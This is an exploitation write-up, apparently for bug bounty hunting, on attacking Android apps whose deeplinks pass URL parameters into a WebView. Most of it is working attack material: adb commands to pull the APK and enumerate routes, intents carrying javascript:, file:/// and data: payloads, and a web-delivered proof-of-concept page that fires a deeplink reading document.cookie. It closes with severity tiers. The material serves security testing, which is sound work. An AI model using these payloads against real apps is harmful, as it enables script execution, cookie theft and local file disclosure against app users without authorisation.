# Android Deeplink WebView Exploitation — XSS, Open Redirect, and LFI via APK Route Enumeration

## Overview

Android apps registering deeplink URI schemes and loading URL parameters into WebView without scheme validation are vulnerable to JavaScript execution (`javascript:`), open redirect, and local file disclosure (`file:///`). Attack surface enumerable by extracting route definition files from APK — React Native apps embed route JSON manifest listing every registered deeplink path and accepted parameters. Any deeplink invocable from web page requires no app-level permissions.

## Indicators

- App uses custom URI scheme registered in `AndroidManifest.xml`
- APK contains route definition file (e.g., `assets/react_native_routes.json`) listing deeplink paths and parameter types
- Routes include params typed as `STRING` or `URL` passed to WebView `loadUrl()`
- WebView doesn't filter `javascript:`, `file:`, or `data:` URI schemes
- Deeplinks exposed to web browsing contexts (intent filter includes `BROWSABLE` category)

## Exploitation

### Step 1: Extract APK

```bash
adb shell pm path com.example.targetapp
adb pull /data/app/com.example.targetapp-1/base.apk
```

### Step 2: Enumerate Deeplink Routes

```bash
strings classes.dex | grep "targetapp://"
unzip -l base.apk | grep -i "routes\|deeplink\|native_routes"
aapt dump xmltree base.apk AndroidManifest.xml | grep -A5 "scheme"
adb shell dumpsys package com.example.targetapp | grep -A5 "scheme"
```

### Step 3: Parse Route Manifest

```json
{
  "uri": "some_webview_route",
  "screen": "SomeWebViewScreen",
  "params": {
    "urlParam": "STRING",
    "entryPoint": "STRING"
  }
}
```

```bash
# Generic ADB template per route
adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://<route>/?<param1>={STRING}&<param2>={STRING}"
```

### Step 4: Identify URL-Accepting Parameters

```bash
# Baseline: confirm WebView loads external URL
adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://some_webview_route/?urlParam=https://target.example.com"
```

### Step 5: Test URI Scheme Mishandling

```bash
# XSS
adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://some_webview_route/?urlParam=javascript:confirm('XSS')"

# LFI
adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://some_webview_route/?urlParam=file:///sdcard/sensitive_file.txt"

# HTML injection
adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://some_webview_route/?urlParam=data:text/html,<h1>injected</h1>"
```

## HTTP Examples

### Web-Triggered Deeplink

```html
<a href="targetapp://some_webview_route/?urlParam=javascript:confirm('XSS')">Click here</a>
<iframe src="targetapp://some_webview_route/?urlParam=javascript:confirm('XSS')"></iframe>
```

## Validation

### CONFIRM

```bash
adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://some_webview_route/?urlParam=https://target.example.com"
# Expected: app opens and WebView navigates to target.example.com
```

### EXPLOIT

```bash
adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://some_webview_route/?urlParam=javascript:confirm(document.cookie)"

adb shell am start -a "android.intent.action.VIEW" \
  -d "targetapp://some_webview_route/?urlParam=file:///sdcard/sensitive_file.txt"
```

### POC — Web-Delivered

```html
<!DOCTYPE html>
<html><body>
<script>
  window.location = "targetapp://some_webview_route/?urlParam=javascript:alert(document.cookie)";
</script>
</body></html>
```

## Key Takeaways

- React Native embeds machine-readable route manifest in APK — full deeplink attack surface enumerable without dynamic instrumentation.
- Where to look: `assets/react_native_routes.json`, `AndroidManifest.xml` intent filters, WebView screens accepting URL params: `url`, `uri`, `targetURI`, `redirectUrl`, `adPreviewUrl`.
- Severity tier: JS execution in privileged WebView (with `addJavascriptInterface`) = P2. Open redirect alone = P4. LFI via `file:///` = P2–P3.
- Web-triggerable = no prerequisites: deeplinks with `BROWSABLE` category invoked from any web page.
- Also test `data:text/html` URIs and WebView configs with `setAllowFileAccessFromFileURLs(true)` or `setAllowUniversalAccessFromFileURLs(true)`.
